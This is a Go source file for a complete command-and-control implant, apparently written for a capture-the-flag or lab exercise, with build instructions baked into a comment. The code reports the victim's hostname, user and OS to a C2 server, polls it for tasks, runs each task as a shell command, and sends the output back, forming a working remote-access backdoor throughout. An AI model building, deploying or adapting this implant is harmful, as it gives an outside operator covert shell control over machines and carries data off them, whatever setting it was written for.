package main

// Build (bake URL+key at compile time):
//   CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build \
//     -ldflags="-s -w -X main.C2URL=http://10.0.0.1:8080 -X main.APIKey=CTF_API_KEY_2024" \
//     -o implant_linux_amd64 .

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"os/signal"
	"os/user"
	"runtime"
	"strings"
	"syscall"
	"time"
)

// Overridable at compile time via -ldflags "-X main.C2URL=... -X main.APIKey=..."
var (
	C2URL  = "http://127.0.0.1:8080"
	APIKey = "CTF_API_KEY_2024"
)

const (
	heartbeatInterval = 30 * time.Second
	pollInterval      = 5 * time.Second
	reconnectDelay    = 10 * time.Second
	cmdTimeout        = 60 * time.Second
)

// ─────────────────── Types ───────────────────

type registerReq struct {
	Hostname     string `json:"hostname"`
	OS           string `json:"os"`
	User         string `json:"user"`
	Architecture string `json:"architecture"`
}

type registerResp struct {
	SessionID string `json:"session_id"`
	Status    string `json:"status"`
}

type task struct {
	ID      string `json:"id"`
	Command string `json:"command"`
	Status  string `json:"status"`
}

type taskResult struct {
	TaskID string `json:"task_id"`
	Status string `json:"status"`
	Output string `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
}

// ─────────────────── HTTP ────────────────────

var httpClient = &http.Client{Timeout: 15 * time.Second}

func post(path string, body any) ([]byte, error) {
	data, err := json.Marshal(body)
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequest(http.MethodPost, C2URL+path, bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")

	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

func get(path string) ([]byte, error) {
	req, err := http.NewRequest(http.MethodGet, C2URL+path, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-API-Key", APIKey)
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64)")

	resp, err := httpClient.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	return io.ReadAll(resp.Body)
}

// ─────────────────── System info ─────────────────────

func gatherInfo() registerReq {
	hostname, _ := os.Hostname()

	username := "unknown"
	if u, err := user.Current(); err == nil {
		username = u.Username
	}

	osStr := runtime.GOOS
	if data, err := os.ReadFile("/etc/os-release"); err == nil {
		for _, line := range strings.Split(string(data), "\n") {
			if strings.HasPrefix(line, "PRETTY_NAME=") {
				osStr = strings.Trim(strings.TrimPrefix(line, "PRETTY_NAME="), `"`)
				break
			}
		}
	}

	return registerReq{
		Hostname:     hostname,
		OS:           osStr,
		User:         username,
		Architecture: runtime.GOARCH,
	}
}

func localIP() string {
	conn, err := net.Dial("udp", "8.8.8.8:80")
	if err != nil {
		return "unknown"
	}
	defer conn.Close()
	return conn.LocalAddr().(*net.UDPAddr).IP.String()
}

// ─────────────────── Command execution ───────────────

func executeCommand(command string) (status, output, errOutput string) {
	ctx, cancel := context.WithTimeout(context.Background(), cmdTimeout)
	defer cancel()

	cmd := exec.CommandContext(ctx, "/bin/sh", "-c", command)
	var stdout, stderr bytes.Buffer
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	runErr := cmd.Run()

	out := stdout.String()
	errStr := stderr.String()

	if ctx.Err() == context.DeadlineExceeded {
		return "error", out, fmt.Sprintf("command timed out after %v", cmdTimeout)
	}
	if runErr != nil {
		return "error", out, fmt.Sprintf("%v\n%s", runErr, errStr)
	}
	return "completed", out, errStr
}

// ─────────────────── Implant ─────────────────────────

type implant struct {
	sessionID string
	quit      chan struct{}
}

func (imp *implant) register() bool {
	info := gatherInfo()
	fmt.Printf("[*] Registering: %s@%s (%s %s)\n", info.User, info.Hostname, info.OS, info.Architecture)
	fmt.Printf("[*] Local IP: %s → C2: %s\n", localIP(), C2URL)

	body, err := post("/api/sessions/register", info)
	if err != nil {
		fmt.Printf("[-] Register failed: %v\n", err)
		return false
	}

	var resp registerResp
	if err := json.Unmarshal(body, &resp); err != nil || resp.SessionID == "" {
		fmt.Printf("[-] Bad register response: %s\n", body)
		return false
	}

	imp.sessionID = resp.SessionID
	fmt.Printf("[+] Registered — session: %s\n", imp.sessionID)
	return true
}

func (imp *implant) heartbeatLoop() {
	ticker := time.NewTicker(heartbeatInterval)
	defer ticker.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-ticker.C:
			_, err := post("/api/sessions/"+imp.sessionID+"/heartbeat", map[string]string{})
			if err != nil {
				fmt.Printf("[-] Heartbeat error: %v\n", err)
			}
		}
	}
}

func (imp *implant) taskLoop() {
	ticker := time.NewTicker(pollInterval)
	defer ticker.Stop()
	for {
		select {
		case <-imp.quit:
			return
		case <-ticker.C:
			imp.processTasks()
		}
	}
}

func (imp *implant) processTasks() {
	body, err := get("/api/sessions/" + imp.sessionID + "/tasks")
	if err != nil {
		return
	}

	var tasks []task
	if err := json.Unmarshal(body, &tasks); err != nil || len(tasks) == 0 {
		return
	}

	for _, t := range tasks {
		fmt.Printf("[>] Task %s: %s\n", t.ID[:8], t.Command)

		// Mark in progress
		post("/api/tasks/"+t.ID+"/start", map[string]string{})

		status, output, errStr := executeCommand(t.Command)

		result := taskResult{
			TaskID: t.ID,
			Status: status,
			Output: output,
		}
		if errStr != "" {
			result.Error = errStr
		}

		post("/api/tasks/result", result)
		fmt.Printf("[+] Task %s → %s\n", t.ID[:8], status)
	}
}

func (imp *implant) run() {
	sigs := make(chan os.Signal, 1)
	signal.Notify(sigs, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigs
		fmt.Println("\n[*] Shutting down...")
		close(imp.quit)
	}()

	for {
		select {
		case <-imp.quit:
			fmt.Println("[*] Implant stopped.")
			return
		default:
		}

		if !imp.register() {
			fmt.Printf("[*] Retrying in %v...\n", reconnectDelay)
			select {
			case <-imp.quit:
				return
			case <-time.After(reconnectDelay):
				continue
			}
		}

		go imp.heartbeatLoop()
		fmt.Printf("[*] Polling every %v — Ctrl+C to stop\n", pollInterval)
		imp.taskLoop()

		// taskLoop exited (quit channel closed)
	}
}

func main() {
	// Runtime overrides via env (optional — ldflags bakes defaults)
	if v := os.Getenv("C2_URL"); v != "" {
		C2URL = v
	}
	if v := os.Getenv("C2_APIKEY"); v != "" {
		APIKey = v
	}
	// Or first CLI arg
	if len(os.Args) >= 2 {
		C2URL = os.Args[1]
	}
	if len(os.Args) >= 3 {
		APIKey = os.Args[2]
	}

	imp := &implant{quit: make(chan struct{})}
	imp.run()
}
